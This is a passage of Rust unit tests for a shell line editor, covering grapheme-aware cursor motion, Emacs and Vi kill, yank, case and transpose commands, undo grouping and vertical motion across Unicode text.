        cursor: usize,
    ) -> (tempfile::TempDir, Editor, ShellState, History) {
        let directory = tempfile::tempdir().unwrap();
        let history = History::new_for_test(0, directory.path().join("history"));
        let mut editor = Editor::new();
        editor.buffer = buffer.into();
        editor.cursor = cursor;
        editor.vi_mode = ViMode::Normal;
        (directory, editor, ShellState::new(false), history)
    }

    #[test]
    fn enter_accepts_completions_indents_or_submits_in_each_editing_mode() {
        use crate::environment::EditingMode;
        for (mode, vi_mode) in [
            (EditingMode::Emacs, ViMode::Insert),
            (EditingMode::Vi, ViMode::Insert),
            (EditingMode::Vi, ViMode::Normal),
        ] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("", 0);
            state.editing_mode = mode;
            editor.vi_mode = vi_mode;
            for (input, directory, expected, submits) in [
                ("    中", Some(false), "    中文 ", false),
                ("    中", Some(true), "    中文", false),
                ("if true; then", None, "if true; then\n    ", false),
                ("echo 中文", None, "echo 中文", true),
            ] {
                editor.buffer = input.into();
                editor.cursor = input.len();
                editor.suggestion = Some(" ghost".into());
                editor.completion_menu = directory.map(|is_dir| {
                    let mut menu = menu_of(&["中文"], "中");
                    menu.completions[0].is_dir = is_dir;
                    menu
                });
                let key = KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE);
                let action = editor.handle_key(key, &mut state, &mut history).unwrap();
                assert_eq!(matches!(action, KeyAction::Submit), submits);
                assert_eq!(editor.buffer, expected);
                assert!(editor.completion_menu.is_none());
                assert_eq!(editor.suggestion.is_none(), submits);
                let normal =
                    state.editing_mode == EditingMode::Vi && editor.vi_mode == ViMode::Normal;
                let cursor = if normal {
                    expected.char_indices().next_back().unwrap().0
                } else {
                    expected.len()
                };
                assert_eq!(editor.cursor, cursor);
            }
        }
    }

    #[test]
    fn grapheme_cursor_matches_full_segmentation_at_every_scalar_boundary() {
        // Check inside clusters as well as between them: edits can join the
        // neighbors around the caret. Mixed pairs exercise context across seams.
        let fragments = [
            "",
            "abc",
            "e\u{301}",
            "\r\n",
            "\u{301}",
            "👩🏽‍💻",
            "🇨🇳🇺🇸🇦",
            "\u{600}a",
            "각",
            "क्‍ष",
            "\n",
            "中",
        ];
        for left in fragments {
            for right in fragments {
                let mut editor = Editor::new();
                editor.buffer = format!("{left}{right}");
                let mut boundaries: Vec<_> = editor
                    .buffer
                    .grapheme_indices(true)
                    .map(|(offset, _)| offset)
                    .collect();
                boundaries.push(editor.buffer.len());
                let positions: Vec<_> = editor
                    .buffer
                    .char_indices()
                    .map(|(p, _)| p)
                    .chain(std::iter::once(editor.buffer.len()))
                    .collect();
                for pos in positions {
                    editor.cursor = pos;
                    let prev = boundaries.iter().copied().rfind(|&p| p < pos).unwrap_or(0);
                    let next = boundaries
                        .iter()
                        .copied()
                        .find(|&p| p > pos)
                        .unwrap_or(editor.buffer.len());
                    let floor = boundaries.iter().copied().rfind(|&p| p <= pos).unwrap();
                    assert_eq!(
                        editor.prev_grapheme_boundary(),
                        prev,
                        "prev {:?}@{pos}",
                        editor.buffer
                    );
                    assert_eq!(
                        editor.next_grapheme_boundary(),
                        next,
                        "next {:?}@{pos}",
                        editor.buffer
                    );
                    assert_eq!(
                        editor.grapheme_start_at_cursor(),
                        floor,
                        "floor {:?}@{pos}",
                        editor.buffer
                    );
                }
            }
        }
    }

    #[test]
    fn grapheme_cursor_keeps_context_after_a_long_ascii_prefix() {
        let mut editor = Editor::new();
        editor.buffer = "a".repeat(100_000) + "🇨🇳🇺🇸👩🏽‍💻e\u{301}";
        let boundaries: Vec<_> = editor
            .buffer
            .grapheme_indices(true)
            .map(|(p, _)| p)
            .chain(std::iter::once(editor.buffer.len()))
            .collect();
        editor.cursor = editor.buffer.len();
        for &expected in boundaries.iter().rev().skip(1).take(10) {
            editor.move_left();
            assert_eq!(editor.cursor, expected);
        }
        for _ in 0..10 {
            editor.move_right();
        }
        assert_eq!(editor.cursor, editor.buffer.len());
    }

    #[test]
    fn vi_replace_replaces_whole_graphemes() {
        for cluster in ["e\u{301}", "👩🏽‍💻", "🇨🇳", "中", "a"] {
            for offset in cluster.char_indices().map(|(i, _)| i) {
                let (_dir, mut editor, _, _) = vi_test_editor(&format!("x{cluster}y"), 1 + offset);
                editor
                    .handle_vi_pending('r', KeyEvent::new(KeyCode::Char('Z'), KeyModifiers::NONE))
                    .unwrap();
                assert_eq!(editor.buffer, "xZy", "{cluster} at {offset}");
                assert_eq!(editor.cursor, 1);
            }
        }
    }

    #[test]
    fn vi_replace_dispatch_preserves_pending_and_regional_indicator_pairing() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("🇨x🇳z", "🇨".len());
        for character in ['r', '🇺'] {
            editor
                .handle_vi_key(
                    KeyEvent::new(KeyCode::Char(character), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
        }
        assert_eq!(editor.buffer, "🇨🇺🇳z");
        assert_eq!(editor.cursor, 0);
        assert_eq!(editor.vi_pending, None);
        editor
            .handle_vi_key(
                KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(editor.buffer, "🇳z");
        assert_eq!(editor.cursor, 0);
    }

    #[test]
    fn vi_replace_normalizes_new_cluster_and_preserves_line_boundary() {
        let (_dir, mut editor, _, _) = vi_test_editor("axz\nnext", 1);
        editor
            .handle_vi_pending(
                'r',
                KeyEvent::new(KeyCode::Char('\u{301}'), KeyModifiers::NONE),
            )
            .unwrap();
        assert_eq!(editor.buffer, "a\u{301}z\nnext");
        assert_eq!(editor.cursor, 0);
        editor.delete_char();
        assert_eq!(editor.buffer, "z\nnext");
        for cursor in [1, editor.buffer.len()] {
            editor.cursor = cursor;
            editor
                .handle_vi_pending('r', KeyEvent::new(KeyCode::Char('Z'), KeyModifiers::NONE))
                .unwrap();
            assert_eq!(editor.buffer, "z\nnext");
            assert_eq!(editor.cursor, cursor);
        }
    }

    #[test]
    fn emacs_word_motion_keeps_decorated_delimiters_atomic() {
        for delimiter in [" \u{301}", "/\u{301}", " ", "/"] {
            let buffer = format!("a{delimiter}word tail");
            let word_start = 1 + delimiter.len();
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(&buffer, 0);
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Right, KeyModifiers::ALT),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, word_start);
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Right, KeyModifiers::ALT),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, word_start + 5);
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Left, KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, word_start);
            assert_eq!(editor.cursor, editor.grapheme_start_at_cursor());
        }
    }

    #[test]
    fn emacs_word_motion_handles_interior_caret_and_empty_buffer() {
        for cluster in ["e\u{301}", "👩‍💻", "🇨🇳"] {
            let mut editor = Editor::new();
            editor.buffer = format!("x {cluster} y");
            for offset in cluster.char_indices().map(|(offset, _)| offset).skip(1) {
                editor.cursor = 2 + offset;
                assert_eq!(editor.prev_word_boundary(), 2);
                assert_eq!(editor.next_word_boundary(), 3 + cluster.len());
            }
        }
        let mut editor = Editor::new();
        editor.buffer = "a/\u{301}word".into();
        editor.cursor = 2;
        assert_eq!(editor.prev_word_boundary(), 1);
        assert_eq!(editor.next_word_boundary(), 4);
        let editor = Editor::new();
        assert_eq!(editor.prev_word_boundary(), 0);
        assert_eq!(editor.next_word_boundary(), 0);
    }

    #[test]
    fn emacs_kill_commands_preserve_grapheme_boundaries() {
        for (buffer, cursor, key, expected, expected_cursor) in [
            ("e\u{301}tail", 1, 'k', "", 0),
            ("e\u{301}tail", 1, 'u', "tail", 0),
            ("e\u{301}tail", 1, 'w', "tail", 0),
            ("a/\u{301}word", 8, 'w', "a/\u{301}", 4),
            ("a/\u{301}word", 2, 'w', "aword", 1),
            ("🇨x🇳", 5, 'w', "🇳", 0),
            ("keep\nabc tail", 8, 'u', "keep\n tail", 5),
            ("keep\nabc tail", 8, 'k', "keep\nabc", 8),
            ("one two", 7, 'w', "one ", 4),
            ("ab\r\nnext", 1, 'k', "a\r\nnext", 1),
            ("ab\r\nnext", 2, 'k', "ab\r\nnext", 2),
            ("ab\r\nnext", 4, 'u', "ab\r\nnext", 4),
        ] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(buffer, cursor);
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Char(key), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, expected, "{key}: {buffer:?}");
            assert_eq!(editor.cursor, expected_cursor);
            assert_eq!(editor.cursor, editor.grapheme_start_at_cursor());
        }
    }

    #[test]
    fn consecutive_kills_yank_in_source_order_in_both_insert_modes() {
        use crate::environment::EditingMode;
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let input = "before\n雪 e\u{301}👍🏽 tail\nafter";
            let caret = "before\n雪 e\u{301}".len();
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(input, caret);
            state.editing_mode = mode;
            editor.vi_mode = ViMode::Insert;
            for c in ['k', 'u'] {
                editor
                    .handle_key(
                        KeyEvent::new(KeyCode::Char(c), KeyModifiers::CONTROL),
                        &mut state,
                        &mut history,
                    )
                    .unwrap();
            }
            assert_eq!(editor.buffer, "before\n\nafter");
            assert_eq!(editor.kills.current(), Some("雪 e\u{301}👍🏽 tail"));
            let action = editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char('y'), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert!(matches!(action, KeyAction::Continue));
            assert_eq!(editor.buffer, input);
            assert_eq!(editor.cursor, "before\n雪 e\u{301}👍🏽 tail".len());
        }
    }

    #[test]
    fn word_kills_move_across_paths_and_stop_at_line_breaks() {
        let control = KeyModifiers::CONTROL;
        let alt = KeyModifiers::ALT;
        for backspace in [
            KeyEvent::new(KeyCode::Char('w'), control),
            KeyEvent::new(KeyCode::Backspace, alt),
            KeyEvent::new(KeyCode::Char('h'), alt | control),
        ] {
            let input = "previous line\n目录/雪/👍🏽/";
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(input, input.len());
            state.editing_mode = crate::environment::EditingMode::Emacs;
            for expected in [
                "previous line\n目录/雪/",
                "previous line\n目录/",
                "previous line\n",
            ] {
                editor
                    .handle_key(backspace, &mut state, &mut history)
                    .unwrap();
                assert_eq!(editor.buffer, expected);
            }
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Char('y'), control),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, input);
            assert_eq!(editor.cursor, input.len());
        }
    }

    #[test]
    fn word_motion_and_forward_kills_do_not_split_clusters_or_reuse_old_kills() {
        let input = "echo e\u{301}/中文 👍🏽";
        let (_dir, mut editor, mut state, mut history) = vi_test_editor(input, 0);
        let alt = KeyModifiers::ALT;
        let control = KeyModifiers::CONTROL;
        for (key, mods, before) in [
            ('f', alt, "echo"),
            ('d', alt, "echo"),
            ('d', alt, "echo"),
            ('y', control, "echo e\u{301}/中文"),
            ('b', alt, "echo e\u{301}/"),
            ('b', control, "echo e\u{301}"),
            ('b', control, "echo "),
            ('d', alt, "echo "),
        ] {
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Char(key), mods),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(&editor.buffer[..editor.cursor], before, "{key}");
        }
        assert_eq!(editor.kills.current(), Some("e\u{301}"));
        assert_eq!(editor.buffer, "echo /中文 👍🏽");
    }

    #[test]
    fn yank_is_local_to_insert_mode_and_cannot_insert_terminal_controls() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("ls", 0);
        let yank = KeyEvent::new(KeyCode::Char('y'), KeyModifiers::CONTROL);
        editor.kills.add("echo ", false, false);
        editor
            .handle_vi_key(yank, &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.buffer, "ls");
        editor.vi_mode = ViMode::Insert;
        for forbidden in ["\x1b[31m", "\u{202e}", "a\rb"] {
            editor.kills.add(forbidden, false, false);
            editor
                .handle_vi_key(yank, &mut state, &mut history)
                .unwrap();
            assert_eq!(editor.buffer, "ls");
        }
        editor.kills.add("echo\n", false, false);
        let action = editor
            .handle_vi_key(yank, &mut state, &mut history)
            .unwrap();
        assert!(matches!(action, KeyAction::Continue));
        assert_eq!(editor.buffer, "echo\nls");
    }

    #[test]
    fn alt_backslash_deletes_horizontal_space_as_one_insert_edit() {
        use crate::environment::EditingMode;
        let delete = KeyEvent::new(KeyCode::Char('\\'), KeyModifiers::ALT);
        let undo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL);
        let redo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::ALT);
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let text = "a \r\ne\u{301} \t \t雪\n  b";
            let at = "a \r\ne\u{301} \t".len();
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(text, at);
            state.editing_mode = mode;
            editor.vi_mode = ViMode::Insert;
            editor.kills.add("kept", false, false);
            for key in [delete, redo] {
                editor.handle_key(key, &mut state, &mut history).unwrap();
                assert_eq!(
                    editor.buffer.split_at(editor.cursor),
                    ("a \r\ne\u{301}", "雪\n  b")
                );
                assert_eq!(editor.kills.current(), Some("kept"));
                editor.handle_key(undo, &mut state, &mut history).unwrap();
                assert_eq!((editor.buffer.as_str(), editor.cursor), (text, at));
            }
        }
    }

    #[test]
    fn alt_backslash_preserves_line_breaks_and_whole_clusters() {
        for (left, right, before, after) in [
            ("a \r\n", " \tb", "a \r\n", "b"),
            ("a \t", "\n  b", "a", "\n  b"),
            ("", " \u{301}x", "", " \u{301}x"),
            ("🇨 ", " 🇦", "", "🇨🇦"),
            (" \t", "", "", ""),
        ] {
            let (_dir, mut editor, _, _) = vi_test_editor(&format!("{left}{right}"), left.len());
            editor.delete_horizontal_space();
            assert_eq!(editor.buffer.split_at(editor.cursor), (before, after));
        }
    }

    #[test]
    fn word_case_and_transpose_are_grapheme_aware_undoable_insert_edits() {
        use crate::environment::EditingMode;
        let ctrl = |ch| KeyEvent::new(KeyCode::Char(ch), KeyModifiers::CONTROL);
        let alt = |ch| KeyEvent::new(KeyCode::Char(ch), KeyModifiers::ALT);
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let (_dir, mut editor, mut state, mut history) =
                vi_test_editor("ßa/e\u{301}COLE-MiX\nNext", 0);
            state.editing_mode = mode;
            editor.vi_mode = ViMode::Insert;
            for (key, left, right) in [
                (alt('u'), "SSA", "/e\u{301}COLE-MiX\nNext"),
                (alt('c'), "SSA/E\u{301}cole", "-MiX\nNext"),
                (alt('l'), "SSA/E\u{301}cole-mix", "\nNext"),
                (alt('u'), "SSA/E\u{301}cole-mix", "\nNext"),
                (alt('t'), "SSA/mix-E\u{301}cole", "\nNext"),
                (ctrl('_'), "SSA/E\u{301}cole-mix", "\nNext"),
                (ctrl('_'), "SSA/E\u{301}cole", "-MiX\nNext"),
                (alt('_'), "SSA/E\u{301}cole-mix", "\nNext"),
            ] {
                editor.handle_key(key, &mut state, &mut history).unwrap();
                assert_eq!(
                    editor.buffer.split_at(editor.cursor),
                    (left, right),
                    "{key:?}"
                );
            }
        }
    }

    #[test]
    fn alt_c_keeps_final_sigma_context_and_handles_case_expansion() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("", 0);
        let capitalize = KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT);
        for (input, expected) in [
            ("ΟΣ", "Ος"),
            ("ßETA", "SSeta"),
            ("İST", "İst"),
            ("e\u{301}COLE", "E\u{301}cole"),
        ] {
            editor.buffer = format!("{input}!");
            editor.cursor = 0;
            editor
                .handle_emacs_key(capitalize, &mut state, &mut history)
                .unwrap();
            assert_eq!(editor.buffer.split_at(editor.cursor), (expected, "!"));
        }
    }

    #[test]
    fn word_edits_keep_separators_and_stop_at_line_boundaries() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("", 0);
        state.editing_mode = crate::environment::EditingMode::Emacs;
        editor.vi_mode = ViMode::Insert;
        for (left, right, key, expected) in [
            ("a", "bc def", 't', ("a", "bc def")),
            ("abc", "-def xyz", 't', ("def-abc", " xyz")),
            ("abc-de", "f xyz", 't', ("def-abc", " xyz")),
            ("prev\n界_雪  ", "", 't', ("prev\n雪_界", "  ")),
            ("abc\nonly", "", 't', ("abc\nonly", "")),
            ("abc", "\nnext", 'u', ("abc", "\nnext")),
            ("pre", "mIXed_text", 'c', ("preMixed", "_text")),
            ("e", "\u{301}cole!", 'u', ("E\u{301}COLE", "!")),
            ("", "İST!", 'l', ("i\u{307}st", "!")),
        ] {
            editor.buffer = format!("{left}{right}");
            editor.cursor = left.len();
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char(key), KeyModifiers::ALT),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer.split_at(editor.cursor), expected);
        }
        state.editing_mode = crate::environment::EditingMode::Vi;
        editor.vi_mode = ViMode::Normal;
        editor.buffer = "one two".into();
        editor.cursor = 4;
        for key in ['c', 'u', 'l', 't'] {
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char(key), KeyModifiers::ALT),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, "one two");
        }
    }

    #[test]
    fn yank_pop_cycles_only_inserted_bytes_and_undo_restores_the_original_draft() {
        use crate::environment::EditingMode;
        let ctrl = |ch| KeyEvent::new(KeyCode::Char(ch), KeyModifiers::CONTROL);
        let alt = |ch| KeyEvent::new(KeyCode::Char(ch), KeyModifiers::ALT);
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            // The first yank joins the leading regional indicator of the suffix.
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("🇳 tail", 0);
            state.editing_mode = mode;
            editor.vi_mode = ViMode::Insert;
            for text in ["雪", "\x1b[31m", "e\u{301}", "🇨"] {
                editor.kills.add(text, false, false);
            }
            for (key, left, right) in [
                (ctrl('y'), "🇨🇳", " tail"),
                (alt('y'), "e\u{301}", "🇳 tail"),
                (alt('y'), "雪", "🇳 tail"),
                (alt('y'), "🇨🇳", " tail"),
                (alt('y'), "e\u{301}", "🇳 tail"),
                (ctrl('_'), "", "🇳 tail"),
                (alt('_'), "e\u{301}", "🇳 tail"),
                // Redo and even a no-op motion end the yank-pop sequence.
                (alt('y'), "e\u{301}", "🇳 tail"),
                (ctrl('e'), "e\u{301}🇳 tail", ""),
                (ctrl('y'), "e\u{301}🇳 taile\u{301}", ""),
                (ctrl('e'), "e\u{301}🇳 taile\u{301}", ""),
                (alt('y'), "e\u{301}🇳 taile\u{301}", ""),
            ] {
                editor.handle_key(key, &mut state, &mut history).unwrap();
                assert_eq!(
                    editor.buffer.split_at(editor.cursor),
                    (left, right),
                    "{key:?}"
                );
            }
        }
    }

    #[test]
    fn kill_ring_preserves_cut_order_and_bounds_retained_storage() {
        let mut ring = KillRing::default();
        for n in 0..=MAX_KILLS {
            ring.add(&n.to_string(), false, false);
        }
        assert_eq!(ring.entries.len(), MAX_KILLS);
        assert_eq!(ring.entries.back().unwrap(), "1");
        ring.rotate();
        ring.add("new", false, false);
        assert_eq!(ring.current(), Some("new"));
        assert_eq!(ring.rotate(), Some(MAX_KILLS.to_string().as_str()));
        ring.add(&"x".repeat(MAX_EDIT_BYTES), false, false);
        assert_eq!(ring.entries.len(), 1);
        ring.add("y", true, true);
        assert_eq!(ring.current().unwrap().len(), MAX_EDIT_BYTES + 1);
        assert_eq!(ring.rotate(), None);
        ring.add("short", false, false);
        assert_eq!(ring.entries.len(), 1);
        assert_eq!(ring.current(), Some("short"));
    }

    #[test]
    fn kill_commands_remove_whole_clusters_from_interior_carets() {
        for cluster in ["e\u{301}", "👩🏽‍💻", "🇨🇳"] {
            for offset in cluster.char_indices().map(|(offset, _)| offset).skip(1) {
                for (key, expected, cursor) in
                    [('k', "p ", 2), ('u', " tail", 0), ('w', "p  tail", 2)]
                {
                    let buffer = format!("p {cluster} tail");
                    let (_dir, mut editor, mut state, mut history) =
                        vi_test_editor(&buffer, 2 + offset);
                    editor
                        .handle_emacs_key(
                            KeyEvent::new(KeyCode::Char(key), KeyModifiers::CONTROL),
                            &mut state,
                            &mut history,
                        )
                        .unwrap();
                    assert_eq!(editor.buffer, expected, "{key}: {buffer:?}@{offset}");
                    assert_eq!(editor.cursor, cursor);
                }
            }
        }
    }

    #[test]
    fn grapheme_range_deletion_normalizes_new_seam_and_keeps_empty_range() {
        let mut editor = Editor::new();
        editor.buffer = "🇨x🇳".into();
        editor.delete_grapheme_range(4, 5);
        assert_eq!(editor.buffer, "🇨🇳");
        assert_eq!(editor.cursor, 0);
        editor.cursor = 4;
        editor.delete_grapheme_range(4, 4);
        assert_eq!(editor.buffer, "🇨🇳");
        assert_eq!(editor.cursor, 4);
    }

    #[test]
    fn grapheme_horizontal_movement_and_delete_are_atomic() {
        for cluster in ["e\u{301}", "👩🏽‍💻", "🇨🇳", "中", "a"] {
            let mut editor = Editor::new();
            editor.buffer = format!("x{cluster}y");
            editor.cursor = 1;
            editor.move_right();
            assert_eq!(editor.cursor, 1 + cluster.len(), "{cluster}");
            editor.move_left();
            assert_eq!(editor.cursor, 1);
            editor.delete_char();
            assert_eq!(editor.buffer, "xy");
        }
    }

    #[test]
    fn grapheme_movement_uses_regional_indicator_pairing_context() {
        let mut editor = Editor::new();
        editor.buffer = "🇨🇳🇺🇸".into();
        editor.move_right();
        assert_eq!(editor.cursor, "🇨🇳".len());
        editor.move_right();
        assert_eq!(editor.cursor, editor.buffer.len());
        editor.move_left();
        editor.delete_char();
        assert_eq!(editor.buffer, "🇨🇳");
        editor.move_left();
        assert_eq!(editor.cursor, 0);
    }

    #[test]
    fn grapheme_delete_after_insertion_does_not_split_new_flag_pair() {
        for key in [KeyCode::Delete, KeyCode::Backspace] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("🇨🇳", 0);
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Char('🇺'), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, "🇺".len());
            editor
                .handle_emacs_key(
                    KeyEvent::new(key, KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, "🇳");
            assert_eq!(editor.cursor, 0);
        }
    }

    #[test]
    fn grapheme_delete_newline_normalizes_new_combining_cluster() {
        let mut editor = Editor::new();
        editor.buffer = "a\n\u{301}b".into();
        editor.cursor = 1;
        editor.delete_char();
        assert_eq!(editor.buffer, "a\u{301}b");
        assert_eq!(editor.cursor, 0);
        editor.delete_char();
        assert_eq!(editor.buffer, "b");
    }

    #[test]
    fn grapheme_backspace_and_vi_end_delete_preserve_neighbors() {
        for cluster in ["e\u{301}", "👩🏽‍💻", "🇨🇳"] {
            let (dir, mut editor, mut state, mut history) =
                vi_test_editor(&format!("x{cluster}y"), 1 + cluster.len());
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Backspace, KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, "xy");
            assert_eq!(editor.cursor, 1);
            editor.buffer = format!("ab{cluster} tail");
            editor.cursor = 0;
            editor.vi_word_end();
            assert_eq!(editor.cursor, 2);
            editor.delete_char();
            assert_eq!(editor.buffer, "ab tail");
            editor.buffer = format!("x{cluster}");
            editor.cursor = editor.buffer.len();
            editor.clamp_vi_normal_cursor();
            assert_eq!(editor.cursor, 1);
            drop(dir);
        }
    }

    #[test]
    fn vertical_motion_keeps_the_original_display_column_through_short_lines() {
        use crate::environment::EditingMode;
        for (editing, vi_mode, down, up) in [
            (
                EditingMode::Emacs,
                ViMode::Insert,
                KeyCode::Down,
                KeyCode::Up,
            ),
            (EditingMode::Vi, ViMode::Insert, KeyCode::Down, KeyCode::Up),
            (
                EditingMode::Vi,
                ViMode::Normal,
                KeyCode::Char('j'),
                KeyCode::Char('k'),
            ),
        ] {
            let first = "界e\u{301}👍🏽";
            let input = format!("{first}!\nx\n\n123456");
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(&input, first.len());
            state.editing_mode = editing;
            editor.vi_mode = vi_mode;
            for _ in 0..3 {
                editor
                    .handle_key(down.into(), &mut state, &mut history)
                    .unwrap();
                assert_eq!(editor.cursor, editor.grapheme_start_at_cursor());
            }
            assert_eq!(&editor.buffer[editor.cursor..], "6");
            for _ in 0..3 {
                editor
                    .handle_key(up.into(), &mut state, &mut history)
                    .unwrap();
            }
            assert_eq!(editor.cursor, first.len());
        }
    }

    #[test]
    fn vertical_motion_keeps_the_goal_at_history_boundaries() {
        for (input, caret, keys) in [
            ("abcdef\nx", 5, [KeyCode::Down, KeyCode::Down, KeyCode::Up]),
            ("x\nabcdef", 7, [KeyCode::Up, KeyCode::Up, KeyCode::Down]),
        ] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(input, caret);
            state.editing_mode = crate::environment::EditingMode::Emacs;
            editor.vi_mode = ViMode::Insert;
            for key in keys {
                editor
                    .handle_key(key.into(), &mut state, &mut history)
                    .unwrap();
            }
            assert_eq!(editor.cursor, caret, "{input:?}");
        }
    }

    #[test]
    fn vertical_motion_restarts_after_an_edit_or_history_navigation() {
        let (dir, mut editor, mut state, _) = vi_test_editor("abcdef\nx\n123456", 5);
        let mut history = History::new_for_test(10, dir.path().join("history"));
        history.add("old command");
        state.editing_mode = crate::environment::EditingMode::Emacs;
        editor.vi_mode = ViMode::Insert;
        for key in [KeyCode::Down, KeyCode::Left, KeyCode::Down] {
            editor
                .handle_key(key.into(), &mut state, &mut history)
                .unwrap();
        }
        assert_eq!(&editor.buffer[editor.cursor..], "123456");
        editor.paste_command("中".into());
        editor
            .handle_key(KeyCode::Up.into(), &mut state, &mut history)
            .unwrap();
        editor
            .handle_key(KeyCode::Up.into(), &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.cursor, 2);
        editor.previous_history(&mut history);
        assert_eq!(editor.buffer, "old command");
        assert!(editor.vertical_goal.is_none());
    }

    #[test]
    fn undo_groups_typed_text_and_restores_unicode_carets_in_insert_modes() {
        use crate::environment::EditingMode;
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("a雪", 1);
            editor.vi_mode = ViMode::Insert;
            state.editing_mode = mode;
            let undo = KeyEvent::new(KeyCode::Char('7'), KeyModifiers::CONTROL);
            let redo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::ALT);
            for ch in "👍🏽e\u{301}".chars() {
                editor
                    .handle_key(KeyCode::Char(ch).into(), &mut state, &mut history)
                    .unwrap();
            }
            let typed = (editor.buffer.clone(), editor.cursor);
            assert_eq!(typed.0, "a👍🏽e\u{301}雪");
            editor.handle_key(undo, &mut state, &mut history).unwrap();
            assert_eq!((editor.buffer.as_str(), editor.cursor), ("a雪", 1));
            editor.handle_key(redo, &mut state, &mut history).unwrap();
            assert_eq!(
                (editor.buffer.as_str(), editor.cursor),
                (typed.0.as_str(), typed.1)
            );
            editor
                .handle_key(KeyCode::Left.into(), &mut state, &mut history)
                .unwrap();
            editor.paste_command("🪴\r\n".into());
            let pasted = (editor.buffer.clone(), editor.cursor);
            editor.handle_key(undo, &mut state, &mut history).unwrap();
            assert_eq!(editor.buffer, typed.0);
            assert_eq!(editor.cursor, "a👍🏽".len());
            editor.handle_key(redo, &mut state, &mut history).unwrap();
            assert_eq!(
                (editor.buffer.as_str(), editor.cursor),
                (pasted.0.as_str(), pasted.1)
            );
            editor.handle_key(undo, &mut state, &mut history).unwrap();
            editor
                .handle_key(KeyCode::Char('!').into(), &mut state, &mut history)
                .unwrap();
            editor.handle_key(redo, &mut state, &mut history).unwrap();
            assert_eq!(editor.buffer, "a👍🏽!e\u{301}雪");
        }
    }

    #[test]
    fn moving_in_an_oversized_paste_keeps_the_small_pre_paste_undo_step() {
        use crate::environment::EditingMode;
        for mode in [EditingMode::Vi, EditingMode::Emacs] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("a", 1);
            state.editing_mode = mode;
            if state.editing_mode == EditingMode::Emacs {
                editor.vi_mode = ViMode::Insert;
            }
            editor.paste_command("x".repeat(MAX_EDIT_BYTES));
            let left = if state.editing_mode == EditingMode::Vi {
                KeyCode::Char('h').into()
            } else {
                KeyEvent::new(KeyCode::Char('b'), KeyModifiers::CONTROL)
            };
            let after_paste = editor.cursor;
            editor.handle_key(left, &mut state, &mut history).unwrap();
            assert_eq!(editor.cursor + 1, after_paste);
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, "a");
            assert!(editor.edits.redo.states.is_empty());
        }
    }

    #[test]
    fn unsuccessful_tab_keeps_the_undo_step_before_an_oversized_paste() {
        let (dir, mut editor, mut state, mut history) = vi_test_editor("echo ", 5);
        editor.vi_mode = ViMode::Insert;
        editor.paste_command(format!(
            "{}/no_match {}",
            dir.path().display(),
            "x".repeat(MAX_EDIT_BYTES)
        ));
        editor.cursor = 5 + dir.path().as_os_str().len() + "/no_match".len();
        for code in [KeyCode::Tab, KeyCode::BackTab] {
            editor
                .handle_key(code.into(), &mut state, &mut history)
                .unwrap();
            assert!(editor.completion_menu.is_none());
            assert_eq!(editor.edits.undo.states.len(), 1);
        }
        editor
            .handle_key(
                KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL),
